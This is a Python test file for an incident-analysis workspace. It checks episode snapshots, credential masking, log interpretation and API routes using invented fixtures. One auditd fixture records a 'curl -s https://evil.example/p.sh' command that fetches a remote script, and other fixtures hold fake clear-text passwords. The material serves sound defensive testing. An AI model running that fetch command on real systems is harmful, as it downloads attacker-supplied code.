"""Spec R8 (stage B1): one store for the investigation workspace. The incident analyzer keeps a snapshot of what the
report is built on (key entities, episodes, the entities that link or drive them, the links, each source's series) in
the investigation's mapper.db; the workspace and the export read only it. Marks of an episode as baseline are kept
per investigation in the same store and survive a new analysis. Invented fixtures only (documentation addresses)."""
from voyager import published
import json
import shutil
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
sys.path.insert(0, str(ROOT / "tests"))

from test_anomalies import IP  # noqa: E402
from test_incident_report import SECRET  # noqa: E402
from test_mapper_stream import stream_copy  # noqa: E402
from test_one_report import DRV, STEADY, build_one  # noqa: E402

from voyager import analyzers  # noqa: E402
from voyager.analyzers.incident import workspace  # noqa: E402


def analyze(ed, out):
    an = analyzers.discover(None)["incident"]
    an.analyze(an.events(ed), out, {"title": "Case", "entities_dir": str(ed)})


class StoreTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.mkdtemp()
        src = Path(cls.tmp) / "src"
        build_one(src)
        cls.ed = Path(cls.tmp) / "case"
        stream_copy(src, cls.ed)
        cls.out = Path(cls.tmp) / "out"
        cls.out.mkdir()
        analyze(cls.ed, cls.out)
        cls.snap = workspace.read(cls.ed)
        cls.eps = {e["id"]: e for e in cls.snap["episodes"]}

    @classmethod
    def tearDownClass(cls):
        shutil.rmtree(cls.tmp, ignore_errors=True)

    def test_the_episodes_are_the_reports(self):
        md = published.path(self.out, "incident_report.md").read_text(encoding="utf-8")
        self.assertEqual(sorted(self.eps, key=lambda n: int(n[1:])), [f"E{i}" for i in range(1, len(self.eps) + 1)])
        for n, e in self.eps.items():
            self.assertIn(f"### {n}: ", md)
        self.assertEqual(self.eps["E4"]["state"], "chain")
        self.assertEqual(self.eps["E4"]["group"], 0)                     # the most likely scenario
        self.assertEqual(self.eps["E9"]["group"], 1)                     # the key entity's logons: another group
        self.assertEqual(self.eps["E7"]["state"], "unlinked")
        self.assertIsNone(self.eps["E7"]["group"])
        self.assertEqual(self.eps["E5"]["creds"], ["K1"])
        self.assertEqual(self.eps["E1"]["kind"], "change")
        self.assertIn("SQL injection", self.eps["E1"]["detections"])

    def test_claims_point_to_stored_witnesses_of_real_episodes(self):
        """E(f): the saved snapshot names each claim's supporting/opposing witnesses; every witness is one stored
        observation at an exact time, its episodes are the report's, and no credential value is in them."""
        cl, ws = self.snap.get("claims"), {w["id"]: w for w in self.snap.get("witnesses") or []}
        self.assertTrue(cl, "snapshot carries no claims")
        k1 = [c for c in cl if c["kind"] == "use" and c.get("cred") == "K1"]
        self.assertEqual([ws[e["w"]]["ref"] for e in k1[0]["support"]], ["cred:K1"])    # no account: its own row
        self.assertEqual(ws[k1[0]["support"][0]["w"]]["eps"], ["E5"])
        # an execution is a command that ran, never a detection the engine counts as an effect
        self.assertNotIn("IDS alert", [c["text"] for c in cl if c["kind"] == "execution"])
        for c in cl:
            for e in c["support"] + c["oppose"]:
                self.assertIn(e["w"], ws)
        for w in ws.values():
            self.assertTrue(set(w["eps"]) <= set(self.eps), w)
            self.assertIn(w["proof"], ("stored", "unavailable"))
        self.assertNotIn(SECRET, json.dumps([cl, list(ws.values())]))

    def test_links_name_their_entity(self):
        links = {(x["from"], x["to"], x["kind"]): x["via"] for x in self.snap["links"]}
        self.assertEqual(links[("E4", "E6", "link")], {"typ": "ip", "value": "203.0.113.9"})
        self.assertIn(("E5", "E4", "corr"), {(x["from"], x["to"], x["kind"]) for x in self.snap["links"]}
                      | {(x["to"], x["from"], x["kind"]) for x in self.snap["links"]})
        self.assertEqual(self.eps["E6"]["link"], {"to": "E4", "via": {"typ": "ip", "value": "203.0.113.9"}})

    def test_entities_are_the_signal_not_every_value(self):
        ents = {e["value"]: e for e in self.snap["entities"]}
        self.assertTrue(ents[IP]["key"])
        self.assertIn("E1", ents[DRV]["drivers"])
        self.assertIn("E1", ents[DRV]["episodes"])
        self.assertNotIn(STEADY, ents)                   # steady in its source: it links and drives nothing
        self.assertFalse(ents["203.0.113.9"]["key"])

    def test_the_key_entity_reaches_every_episode_on_it(self):
        """Its detections too (their value is the key entity), not only its changes; the account's episodes are
        not the address's."""
        ents = {e["value"]: e for e in self.snap["entities"]}
        for n in ("E1", "E2", "E3", "E4", "E5", "E6", "E7"):
            self.assertIn(n, ents[IP]["episodes"])
        self.assertNotIn("E8", ents[IP]["episodes"])

    def test_a_detection_on_two_key_entities_belongs_to_both(self):
        """A detection on several mapped values names them joined (" | " for a shared finding, " + " for a grouped
        pull): each key entity among them is linked to it, a value merely containing one is not."""
        keys = {"203.0.113.7", "jdoe"}
        self.assertEqual(workspace.keys_named("203.0.113.7 | JDOE", keys), ["203.0.113.7", "jdoe"])
        self.assertEqual(workspace.keys_named("jdoe + 203.0.113.7", keys), ["jdoe", "203.0.113.7"])
        self.assertEqual(workspace.keys_named("203.0.113.70", keys), [])
        self.assertEqual(workspace.keys_named(None, keys), [])

    def test_each_source_has_its_series(self):
        web = dict(map(tuple, self.snap["series"]["web · access"]))
        self.assertEqual(max(web.values()), 80)                         # the spike hour, as the report says
        self.assertEqual(self.snap["keys"], [IP])
        self.assertEqual(len(self.snap["period"]), 2)

    def test_no_credential_value_in_the_store(self):
        self.assertNotIn(SECRET, json.dumps(self.snap))
        creds = workspace.read_creds(self.ed)
        row = next(c for c in creds if SECRET in c["value"])
        # Release 18.8 / 18.11: each credential row carries inline log excerpts (samples) and semantic cred_type
        self.assertTrue(row.get("samples"))
        self.assertIn(SECRET, row["samples"][0][3])
        self.assertEqual(row.get("cred_type"), "Password")

    def test_v2_structured_report_and_maltego_metadata(self):
        self.assertEqual(self.snap["version"], 2)
        self.assertIn("kpis", self.snap)
        self.assertIn("answers", self.snap)
        self.assertIn("indicators", self.snap)
        self.assertIn("actions", self.snap)
        self.assertIn("cred_nodes", self.snap)
        self.assertIn("sources_graph", self.snap)
        self.assertIn("http_analysis", self.snap)
        self.assertTrue(any(s["name"] == "web · access" and s["events"] > 0 for s in self.snap["sources_graph"]))
        self.assertGreaterEqual(self.snap["http_analysis"]["stats"]["total_http_events"], 1)
        self.assertGreaterEqual(self.snap["http_analysis"]["stats"]["matched_payloads"], 1)
        self.assertTrue(any(it["origin"] == "http_logs" and it["category"] == "sqli"
                            for it in self.snap["http_analysis"]["items"]))
        self.assertTrue(all("headline" in e and "summary" in e for e in self.snap["episodes"]))
        # Change-episode drivers appear in indicators as well as detections
        ind_vals = {v for r in self.snap["indicators"] for v in r["values"]}
        self.assertIn(DRV, ind_vals)
        # Key entity carries an inferred Maltego icon kind
        key_ent = next(e for e in self.snap["entities"] if e["key"])
        self.assertEqual(key_ent["kind"], "ip")
        # infer_type classifies common analyst entity types cleanly
        self.assertEqual(workspace.infer_type("198.51.100.77"), "ip")
        self.assertEqual(workspace.infer_type("jdoe@example.com"), "email")
        self.assertEqual(workspace.infer_type("https://portal.example/x"), "url")
        self.assertEqual(workspace.infer_type("evil.example"), "domain")
        self.assertEqual(workspace.infer_type("app-02"), "host")
        self.assertEqual(workspace.infer_type("jdoe"), "account")
        # Interpreted log events: raw Windows XmlWinEventLog 4648 turns into plain-English summary + canonical fields
        xml_4648 = ("Name=Microsoft-Windows-Security-Auditing Guid={54849625-5478-4994-a5ba-3e3b0328c30d} "
                    "EventID=4648 SubjectUserName=alice TargetUserName=svc_backup ProcessName=C:\\Windows\\System32\\runas.exe "
                    "IpAddress=203.0.113.10")
        interp_sum, interp_fields = workspace._interpret_event(xml_4648, "dc-01")
        self.assertIn("Explicit credential logon (Event 4648)", interp_sum)
        self.assertIn("alice", interp_sum)
        self.assertIn("svc_backup", interp_sum)
        self.assertIn("runas.exe", interp_sum)
        self.assertEqual(interp_fields.get("event_id"), "4648")
        # Release 18.13: Linux auditd JSON & Cloud API audit JSON render as human-readable summaries (never raw JSON)
        audit_json = json.dumps({
            "ID": "1700000200.001:10002",
            "SYSCALL": {"arch": "0xc000003e", "syscall": 59, "success": "yes", "exit": 0, "ppid": 336171,
                        "pid": 336172, "auid": 25865, "uid": 0, "exe": "/usr/bin/bash", "comm": "bash"},
            "EXECVE": {"argc": 3, "a0": "/bin/bash", "a1": "-c", "a2": "curl -s https://evil.example/p.sh"},
            "CWD": {"cwd": "/tmp"},
        })
        aud_sum, aud_f = workspace._interpret_event(audit_json, "srv-01", "Shell command")
        self.assertIn("Process executed (execve)", aud_sum)
        self.assertIn("curl -s https://evil.example/p.sh", aud_sum)
        self.assertNotIn('{"ID"', aud_sum)
        self.assertEqual(aud_f.get("syscall"), "execve")
        self.assertEqual(aud_f.get("auid"), "25865")
        self.assertEqual(aud_f.get("cwd"), "/tmp")
        ct_json = json.dumps({
            "eventName": "CreateAccessKey", "eventSource": "iam.cloud.example",
            "userIdentity": {"userName": "deploy-bot"}, "sourceIPAddress": "203.0.113.9", "region": "eu-west-1",
        })
        ct_sum, ct_f = workspace._interpret_event(ct_json, "cloud")
        self.assertIn("Cloud API CreateAccessKey (iam)", ct_sum)
        self.assertIn("deploy-bot", ct_sum)
        self.assertNotIn("{", ct_sum)
        self.assertEqual(ct_f.get("src_ip"), "203.0.113.9")
        # Structured executive answers carry scannable headline/metrics/bullets fields
        start_ans = next(a for a in self.snap["answers"] if a["key"] == "how_it_started")
        self.assertTrue(start_ans.get("headline"))
        self.assertIsInstance(start_ans.get("metrics"), list)
        self.assertIsInstance(start_ans.get("bullets"), list)
        # Snapshot episode events carry interpreted summary & fields alongside raw text
        ev_eps = [e for e in self.snap["episodes"] if e.get("events")]
        self.assertTrue(ev_eps)
        first_ev = ev_eps[0]["events"][0]
        self.assertEqual(len(first_ev), 5)
        self.assertTrue(isinstance(first_ev[3], str) and first_ev[3])
        self.assertIsInstance(first_ev[4], dict)

    def test_semantic_relations_and_user_password_hard_links(self):
        rels = self.snap.get("relations") or []
        self.assertTrue(rels)
        # Direct entity-to-entity links carry severity, episodes & sources (no E#/H#/K# abstract node endpoints)
        for r in rels:
            self.assertIn(r["sev"], ("high", "medium", "low"))
            self.assertNotIn(r["from_typ"], ("episode", "http", "cred"))
            self.assertNotIn(r["to_typ"], ("episode", "http", "cred"))
            self.assertNotRegex(r["label"], r"\bK\d+\b")
        # Exfil / detection / HTTP links present directly between concrete entities
        self.assertTrue(any(r["cat"] in ("detection", "exfil", "http") and r["sev"] == "high" for r in rels))
        # Unmapped clear-text secret NEVER leaks into snap["relations"]
        self.assertNotIn(SECRET, json.dumps(rels))
        # User <-> Password hard identity link:
        # - unmapped: NEVER emits a K# node; links Host -> Account directly when both exist
        # - mapped: emits hard Account -> mapped password key link labeled "password" (no K#)
        from voyager.analyzers.incident import creds as cr
        sample_creds = [{
            "n": "K1", "value": "S3cr3t!Pass99", "verdict": cr.CLEAR, "account": "jdoe",
            "hosts": {"web-01"}, "sources": ["app · access"], "events": 3, "t0": 100, "t1": 200,
            "steps": [{"n": "E4"}],
        }]
        r_unmapped = workspace._build_relations([], sample_creds, {}, [], {}, ["web-01"])
        self.assertFalse(any(r["to_typ"] == "cred" or r["from_typ"] == "cred" for r in r_unmapped))
        host_acc = [r for r in r_unmapped if r["cat"] == "cred"]
        self.assertEqual(len(host_acc), 1)
        self.assertEqual((host_acc[0]["from_val"], host_acc[0]["to_typ"], host_acc[0]["to_val"]),
                         ("web-01", "account", "jdoe"))
        self.assertEqual(host_acc[0]["episodes"], ["E4"])
        r_mapped = workspace._build_relations([], sample_creds, {"s3cr3t!pass99": "S3cr3t!Pass99"}, [], {},
                                              ["web-01", "S3cr3t!Pass99"])
        hard_mp = [r for r in r_mapped if r["hard"] and r["cat"] == "user_cred"]
        self.assertEqual(len(hard_mp), 1)
        self.assertEqual((hard_mp[0]["from_val"], hard_mp[0]["to_typ"], hard_mp[0]["to_val"], hard_mp[0]["label"]),
                         ("jdoe", "cred_key", "S3cr3t!Pass99", "password"))

    def test_mapped_password_key_resolves_detect_label_to_real_password_and_hard_link(self):
        """Release 18.5 (issue #1): detect.py stores mapped credential seeds in res['keys'] as
        'password of <user> (K##)' / 'password K##'. workspace.snapshot() + save() must resolve those back to
        the real mapped password string with a hard Account -> Password link and ZERO 'password of ... (K##)' nodes."""
        from voyager.analyzers import incident
        from voyager.analyzers.incident import creds as cr
        pw = "Zq7!mPw2xL"
        tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, tmp, True)
        ed = tmp / "entities"
        ed.mkdir()
        (ed / "case.json").write_text(json.dumps({"seeds": [
            {"value": "203.0.113.9", "slug": "01_ip"},
            {"value": pw, "kind": "credential", "slug": "02_cred-deadbeef"},
        ]}), encoding="utf-8")
        res = {
            "period": [100, 1000],
            "keys": ["203.0.113.9", "password of jdoe (K1)"],
            "series": {},
            "hits": [{"t": 200, "host": "web-01", "raw": f"login user=jdoe password={pw} ok", "idx": "os", "st": "app"}],
            "findings": [{
                "id": "d1", "rule": "leak.secret", "cat": "leak", "title": "Credential in clear",
                "source": "os · app", "idx": "os", "st": "app", "t0": 200, "t1": 200,
                "count": 1, "sev": "high", "criterion": "", "detail": "", "hits": [0],
                "value": "password of jdoe (K1)",
            }],
        }
        model = incident.build(res, {"203.0.113.9", pw})
        model["cred_seeds"] = [pw]
        workspace.save(ed, res, model, title="Case")
        snap = workspace.read(ed)
        # Keys and key entities hold the real mapped password, never "password of jdoe (K1)"
        self.assertIn(pw, snap["keys"])
        self.assertFalse(any("password of" in k.lower() or "(k1)" in k.lower() for k in snap["keys"]))
        cred_ent = next(e for e in snap["entities"] if e.get("key") and e["value"] == pw)
        self.assertEqual(cred_ent["kind"], "cred")
        # Hard violet Account -> Password link is emitted with no K## anywhere
        hard = [r for r in snap["relations"] if r.get("hard") and r.get("cat") == "user_cred"]
        self.assertEqual(len(hard), 1)
        self.assertEqual((hard[0]["from_typ"], hard[0]["from_val"], hard[0]["to_typ"], hard[0]["to_val"]),
                         ("account", "jdoe", "cred_key", pw))
        for r in snap["relations"]:
            self.assertNotIn("password of", r["from_val"].lower())
            self.assertNotIn("password of", r["to_val"].lower())
            self.assertNotRegex(r["label"], r"\bK\d+\b")
        # Masked account names like "pass**" are rejected by _clean_account
        self.assertEqual(cr._clean_account("pass**"), "")

    def test_workspace_js_has_compact_layout_deep_zoom_stable_poll_and_timeline_gating(self):
        """Release 18.5 (issue #1): verify zoom-out floor (0.02), camera preservation on live poll,
        component-aware force packing, and strict timeline playhead gating."""
        from voyager.analyzers.incident.pages import workspace_js
        js = workspace_js()     # app/static/js/workspace/*.js joined in load order
        self.assertIn("Math.max(0.02,", js)
        self.assertIn("userMovedCam", js)
        self.assertIn("snapshotDataSig", js)
        self.assertIn("const components = []", js)
        self.assertNotIn('if (item.layer === "key" || item.hard) return true;', js)

    def test_logons_executive_card_deduplicates_locked_accounts_and_shows_failure_targets(self):
        """Release 18.15 (issue #1): an account locked across multiple hosts is counted ONCE in
        the Logons executive card (with host/event breakdown and top failure targets), never repeated N times."""
        from voyager.analyzers import incident
        from voyager.analyzers.incident import workspace as ws_mod
        res = {
            "period": [1000, 2000],
            "hits": [],
            "findings": [],
            "logons": {
                "analysis": {
                    "logons": 184174,
                    "totals": {"success": 183965, "failure": 205, "locked": 4},
                    "sources": {"10.0.0.5": 209},
                    "accounts": [
                        {"account": "svc_app", "target_host": "dc-01", "target": "dc-01",
                         "attempts": 50, "success": 0, "locked": 1, "via": [], "os_users": [], "sources": [],
                         "first_failure": 1000, "last_failure": 1100, "first_success": None, "last_success": None,
                         "success_after_lock": False,
                         "groups": [{"result": "locked", "code": "0xc0000234", "meaning": "account locked", "count": 50}]},
                        {"account": "svc_app", "target_host": "dc-02", "target": "dc-02",
                         "attempts": 40, "success": 0, "locked": 1, "via": [], "os_users": [], "sources": [],
                         "first_failure": 1010, "last_failure": 1110, "first_success": None, "last_success": None,
                         "success_after_lock": False,
                         "groups": [{"result": "locked", "code": "0xc0000234", "meaning": "account locked", "count": 40}]},
                        {"account": "svc_app", "target_host": "dc-03", "target": "dc-03",
                         "attempts": 30, "success": 0, "locked": 1, "via": [], "os_users": [], "sources": [],
                         "first_failure": 1020, "last_failure": 1120, "first_success": None, "last_success": None,
                         "success_after_lock": False,
                         "groups": [{"result": "locked", "code": "0xc0000234", "meaning": "account locked", "count": 30}]},
                        {"account": "svc_app", "target_host": "dc-04", "target": "dc-04",
                         "attempts": 89, "success": 0, "locked": 1, "via": [], "os_users": [], "sources": [],
                         "first_failure": 1030, "last_failure": 1130, "first_success": None, "last_success": None,
                         "success_after_lock": False,
                         "groups": [{"result": "locked", "code": "0xc0000234", "meaning": "account locked", "count": 89}]},
                    ],
                },
                "after": [],
                "rows": [],
            },
        }
        model = incident.build(res, set())
        cards = ws_mod._structured_answers(res, model, incident.episodes_of(res, model))
        lg_card = next(c for c in cards if c["label"] == "Logons")
        self.assertIn("1 locked account", lg_card["metrics"])
        self.assertNotIn("4 locked", lg_card["metrics"])
        locked_b = next(b for b in lg_card["bullets"] if b["k"] == "Locked")
        self.assertEqual(locked_b["v"].count("svc_app"), 1)
        self.assertIn("4 lockout event(s)", locked_b["v"])
        top_b = next(b for b in lg_card["bullets"] if b["k"] == "Top failure targets")
        self.assertIn("svc_app@dc-04: 89 failed", top_b["v"])
        self.assertIn("0xc0000234", top_b["v"])
        acc_b = next(b for b in lg_card["bullets"] if b["k"] == "What svc_app accessed")
        self.assertIn("4 target(s)", acc_b["v"])

    def test_account_profiles_consolidate_targets_and_extract_cross_log_activity_from_mapper_db(self):
        """Release 18.16: one unified profile per unique account with targets, programs, hourly rates,
        listener connections, and cross-log actions/sources/co-entities queried from mapper.db (secrets masked)."""
        import sqlite3
        from voyager import mapper_store
        from voyager.analyzers import incident
        from voyager.analyzers.auth import report as auth_report
        from voyager.analyzers.incident import workspace as ws_mod

        ev_list = [
            {"kind": "logon", "t": 1700000000, "account": "svc_app", "target": "CORPDB", "target_host": "db-01",
             "result": "success", "code": "0", "meaning": "success", "src_ip": "192.0.2.5", "src_host": "app-01",
             "os_user": "tomcat", "program": "JDBC Thin Client", "privilege": "", "auth": "DATABASE",
             "via": "", "sourcetype": "corp:db:audit",
             "raw": 'ACTION_NAME="LOGON" USERNAME="svc_app" password=S3cretValue1! OK'},
            {"kind": "logon", "t": 1700000060, "account": "svc_app", "target": "CORPDB", "target_host": "db-01",
             "result": "success", "code": "0", "meaning": "success", "src_ip": "192.0.2.5", "src_host": "app-01",
             "os_user": "tomcat", "program": "JDBC Thin Client", "privilege": "", "auth": "DATABASE",
             "via": "", "sourcetype": "corp:db:audit",
             "raw": 'ACTION_NAME="LOGON" USERNAME="svc_app" OK'},
            {"kind": "logon", "t": 1700003600, "account": "svc_app", "target": "FINDB", "target_host": "db-02",
             "result": "locked", "code": "28000", "meaning": "account locked", "src_ip": "192.0.2.9", "src_host": "jump-01",
             "os_user": "root", "program": "dbcli", "privilege": "DBA", "auth": "DATABASE",
             "via": "", "sourcetype": "corp:db:audit",
             "raw": 'ACTION_NAME="LOGON" USERNAME="svc_app" RETURNCODE="28000"'},
            {"kind": "connection", "t": 1700000010, "account": "tomcat", "target": "CORPDB", "target_host": "db-01",
             "result": "success", "code": "0", "meaning": "connection established", "src_ip": "192.0.2.5",
             "src_host": "app-01", "os_user": "tomcat", "program": "JDBC Thin Client", "privilege": "",
             "auth": "", "via": "establish", "sourcetype": "corp:db:listener", "raw": "listener ok"},
        ]
        an = auth_report.analyse(ev_list)

        with tempfile.TemporaryDirectory() as tmp:
            ed = Path(tmp)
            (ed / "case.json").write_text(json.dumps({
                "seeds": [{"value": "svc_app", "slug": "01_svc_app"}]
            }), encoding="utf-8")
            con = sqlite3.connect(ed / "mapper.db")
            con.executescript(mapper_store.SCHEMA)
            con.execute("CREATE TABLE anom_run (run TEXT PRIMARY KEY, idx TEXT, st TEXT)")
            con.execute("INSERT INTO anom_run VALUES ('seeds/01_svc_app/raw/db__audit', 'db', 'corp:db:audit')")
            con.execute("INSERT INTO anom_run VALUES ('seeds/01_svc_app/raw/web__api', 'web', 'http:access')")
            con.execute("INSERT INTO sample_ev (id, h, t, raw) VALUES (1, X'01', 1700000100, ?)",
                        ('ACTION_NAME="SELECT" USERNAME="svc_app" OBJ_NAME="CUSTOMERS_PII" password=S3cretValue1!',))
            con.execute("INSERT INTO sample_ev (id, h, t, raw) VALUES (2, X'02', 1700000200, ?)",
                        ('GET /api/v1/customers?user=svc_app HTTP/1.1 200',))
            con.execute("INSERT INTO ent VALUES ('seeds/01_svc_app/raw/web__api', '', 'user', 'svc_app', 'svc_app', 42, 1700000100, 1700000900)")
            con.execute("INSERT INTO ent VALUES ('seeds/01_svc_app/raw/web__api', '', 'url', '/api/v1/customers', '/api/v1/customers', 42, 1700000100, 1700000900)")
            con.execute("INSERT INTO ent_sample VALUES ('seeds/01_svc_app/raw/web__api', '', 'user', 'svc_app', 0, 2)")
            con.execute("INSERT INTO kind VALUES ('seeds/01_svc_app/raw/db__audit', '', 'sig_sel', 350, 1700000100, 1700000900, 1)")
            con.execute("INSERT INTO kind VALUES ('seeds/01_svc_app/raw/db__audit', '', 'sig_log', 10000, 1700000000, 1700003600, 1)")
            con.execute("INSERT INTO kind_fam VALUES ('seeds/01_svc_app/raw/db__audit', '', 'sig_sel', 'app', 'user', 'SELECT', ?)",
                        (json.dumps({"user": "svc_app", "object": "CUSTOMERS_PII", "action": "SELECT"}),))
            con.execute("INSERT INTO kind_fam VALUES ('seeds/01_svc_app/raw/db__audit', '', 'sig_log', 'app', 'user', 'LOGON', ?)",
                        (json.dumps({"user": "svc_app", "action": "LOGON"}),))
            con.commit()
            con.close()

            res = {"period": [1700000000, 1700003600], "hits": [], "findings": [],
                   "logons": {"analysis": an, "after": [], "rows": []}}
            model = incident.build(res, set())
            profs = ws_mod._account_profiles(res, model, ed=ed)
            self.assertEqual(len(profs), 1)
            p = profs[0]
            self.assertEqual(p["account"], "svc_app")
            self.assertTrue(p["is_compromised"])
            self.assertEqual((p["ok"], p["bad"], p["locked"]), (2, 1, 1))
            self.assertEqual(len(p["targets"]), 2)
            self.assertEqual(p["top_programs"][0][0], "JDBC Thin Client")
            self.assertEqual(p["hourly_summary"]["active_hours"], 2)
            self.assertEqual(len(p["connections"]), 1)
            # Non-logon action SELECT is ranked BEFORE pure LOGON!
            self.assertEqual(p["actions"][0]["action"], "SELECT")
            self.assertIn("object=CUSTOMERS_PII", p["actions"][0]["objects"])
            # Cross-log source & co-occurring URL extracted
            self.assertTrue(any(s["source"] == "web · http:access" and s["events"] == 42 for s in p["activity_sources"]))
            self.assertTrue(any(ce["value"] == "/api/v1/customers" for ce in p["co_entities"]))
            # Secret never leaks in any profile sample raw text
            self.assertNotIn("S3cretValue1!", json.dumps(p))
            # Executive Logons card surfaces both target access & cross-log activity
            cards = ws_mod._structured_answers(res, model, incident.episodes_of(res, model), account_profiles=profs)
            lg_card = next(c for c in cards if c["label"] == "Logons")
            self.assertTrue(any(b["k"] == "Cross-log activity" and "SELECT" in b["v"] for b in lg_card["bullets"]))

    def test_a_mark_as_baseline_is_kept_across_analyses_and_reversible(self):
        key = self.eps["E10"]["key"]
        self.assertFalse(self.eps["E10"]["marked"])
        workspace.mark(self.ed, key, True)
        analyze(self.ed, self.out)                         # a new job writes the snapshot again
        got = {e["id"]: e for e in workspace.read(self.ed)["episodes"]}
        self.assertTrue(got["E10"]["marked"])
        self.assertFalse(got["E4"]["marked"])
        workspace.mark(self.ed, key, False)
        self.assertFalse({e["id"]: e for e in workspace.read(self.ed)["episodes"]}["E10"]["marked"])

    def test_the_live_report_is_the_reports_own_body(self):
        html = published.path(self.out, "incident_report.html").read_text(encoding="utf-8")
        body = html[html.index("<body>") + len("<body>"):html.index("<script>")].strip()
        frag = workspace.read_report(self.ed)
        self.assertEqual(frag.strip(), body)                            # one renderer: the pane is the report
        self.assertIn('data-ep="E4"', frag)
        cred = frag.index("<h2>Credentials found</h2>")
        self.assertNotIn(SECRET, frag[:cred])                           # in clear only in its own table
        self.assertNotIn(SECRET, frag[frag.index("<h2", cred + 5):])

    def test_nothing_before_the_first_analysis(self):
        empty = Path(self.tmp) / "empty"
        empty.mkdir()
        self.assertIsNone(workspace.read(empty))


class DropTest(unittest.TestCase):
    def test_nothing_left_to_tell_leaves_no_workspace(self):
        from app.services import workbench as wb
        with tempfile.TemporaryDirectory() as tmp:
            d = Path(tmp) / "inv"
            src = Path(tmp) / "src"
            build_one(src)
            stream_copy(src, d / "entities")
            (d / "out").mkdir()
            analyze(d / "entities", d / "out")
            key = workspace.read(d / "entities")["episodes"][0]["key"]
            workspace.mark(d / "entities", key, True)
            wb._drop_report(d)               # the last mapped value removed: no report of what is gone
            self.assertIsNone(workspace.read(d / "entities"))
            self.assertIsNone(workspace.read_report(d / "entities"))
            analyze(d / "entities", d / "out")
            self.assertTrue(workspace.read(d / "entities")["episodes"][0]["marked"])   # the marks stay


class RouteTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.TemporaryDirectory()
        from app import create_app
        from app.models import database as _db
        from app.services import session as _sess
        from app.services import workbench as wb
        cls._paths = (_db.DB_PATH, _sess.COOKIE_DIR)
        cls.wb, cls._inv_root = wb, wb.core.INV_ROOT
        wb.core.INV_ROOT = Path(cls.tmp.name) / "investigations"
        cls.app = create_app(data_dir=cls.tmp.name)
        cls.token = cls.app.config["VOYAGER_TOKEN"]
        d = wb.core.INV_ROOT / "case"
        src = Path(cls.tmp.name) / "src"
        build_one(src)
        stream_copy(src, d / "entities")
        (d / "investigation.json").write_text(json.dumps({"slug": "case", "name": "Case"}))
        analyze(d / "entities", d / "entities")         # where the app's report job writes it

    @classmethod
    def tearDownClass(cls):
        from app.models import database as _db
        from app.services import session as _sess
        _db.DB_PATH, _sess.COOKIE_DIR = cls._paths
        cls.wb.core.INV_ROOT = cls._inv_root
        cls.tmp.cleanup()

    def client(self):
        c = self.app.test_client()
        c.environ_base["HTTP_X_VOYAGER_TOKEN"] = self.token
        return c

    def test_workspace_expand_posts_to_the_registered_entity_route(self):
        import re
        from unittest.mock import patch
        from voyager.analyzers.incident.pages import workspace_js

        expand = workspace_js().split("async function expandEntityInSplunk(value)", 1)[1].split("\n  }", 1)[0]
        address = re.search(r'fetch\("([^"]+)" \+ encodeURIComponent\(SLUG\) \+ "([^"]+)"', expand)
        self.assertIsNotNone(address)
        self.assertIn('method: "POST"', expand)
        self.assertIn("JSON.stringify({ values: [v] })", expand)
        url = address[1] + "case" + address[2]
        with patch.object(self.wb, "start_entities", return_value="job-a") as queue:
            response = self.client().post(url, json={"values": ["192.0.2.7"]})
            self.assertEqual(response.status_code, 200)
            self.assertEqual(response.get_json(), {"status": "started", "job": "job-a"})
            queue.assert_called_once()
            self.assertEqual(queue.call_args.args[:2], ("case", ["192.0.2.7"]))

    def test_the_workspace_is_served_and_marks_go_back_to_the_store(self):
        got = self.client().get("/api/inv/case/workspace").get_json()
        e10 = next(e for e in got["episodes"] if e["id"] == "E10")
        r = self.client().post("/api/inv/case/workspace/baseline", json={"key": e10["key"], "on": True})
        self.assertEqual(r.status_code, 200)
        got = self.client().get("/api/inv/case/workspace").get_json()
        self.assertTrue(next(e for e in got["episodes"] if e["id"] == "E10")["marked"])
        r = self.client().post("/api/inv/case/workspace/baseline", json={"key": "no such episode", "on": True})
        self.assertEqual(r.status_code, 404)

    def test_no_workspace_before_an_analysis(self):
        self.assertEqual(self.client().get("/api/inv/nosuch/workspace").status_code, 404)
        self.assertEqual(self.client().get("/api/inv/nosuch/workspace/report").status_code, 404)

    def test_the_workspace_says_whether_jobs_run(self):
        self.assertEqual(self.client().get("/api/inv/case/workspace").get_json()["jobs_running"], 0)
        d = self.wb.core.INV_ROOT / "fresh"                     # not analysed yet: it says so, and whether a job runs
        d.mkdir()
        (d / "investigation.json").write_text(json.dumps({"slug": "fresh", "name": "Fresh"}))
        r = self.client().get("/api/inv/fresh/workspace")
        self.assertEqual((r.status_code, r.get_json()["jobs_running"]), (404, 0))
        from app.services.workbench import problems
        self.assertIn("workspace missing", problems.status_line(d))

    def test_the_live_report_is_served_with_its_style(self):
        got = self.client().get("/api/inv/case/workspace/report").get_json()
        self.assertIn('data-ep="E4"', got["html"])
        self.assertIn("div.card", got["css"])
        light = self.client().get("/api/inv/case/workspace/report?creds=1").get_json()
        self.assertEqual(light, {"creds": got["creds"]})
        self.assertNotIn(SECRET, got["html"][:got["html"].index("<h2>Credentials found</h2>")])
        self.assertTrue(any(SECRET in c["value"] for c in got["creds"]))

    def test_live_workspace_loads_before_job_history_and_binds_details_to_the_view(self):
        from unittest.mock import patch
        from app.services.workbench import jobs, problems
        c = self.client()
        base = "/api/inv/case/workspace"
        full = c.get(base).get_json()
        with patch.object(jobs, "jobs_running", wraps=jobs.jobs_running) as scan, \
                patch.object(self.wb, "jobs_running", wraps=self.wb.jobs_running) as count:
            r = c.get(base + "?view=live")
            lines = r.get_data().splitlines()
            self.assertEqual(scan.call_count + count.call_count, 0)
            self.assertEqual(r.mimetype, "application/x-ndjson")
            tag = r.headers["ETag"]
            self.assertEqual(r.headers["Cache-Control"], "no-store")
            head, *batches, end = [json.loads(line) for line in lines]
            self.assertEqual(end, {"done": True})
            self.assertEqual(head["total"], len(full["episodes"]))
            got = head["snapshot"]
            got["episodes"] = [ep for batch in batches for ep in batch]
            self.assertEqual(got, {k: v for k, v in full.items() if k not in ("links", "jobs_running")})
            self.assertNotIn(SECRET, r.get_data(as_text=True))
            poll = c.get(base + "?view=live", headers={"If-None-Match": tag})
            self.assertEqual(poll.status_code, 304)
            self.assertEqual(poll.headers["X-Workspace-Jobs"], "0")
            self.assertEqual(scan.call_count + count.call_count, 1)
        details = base + "/report?creds=1"
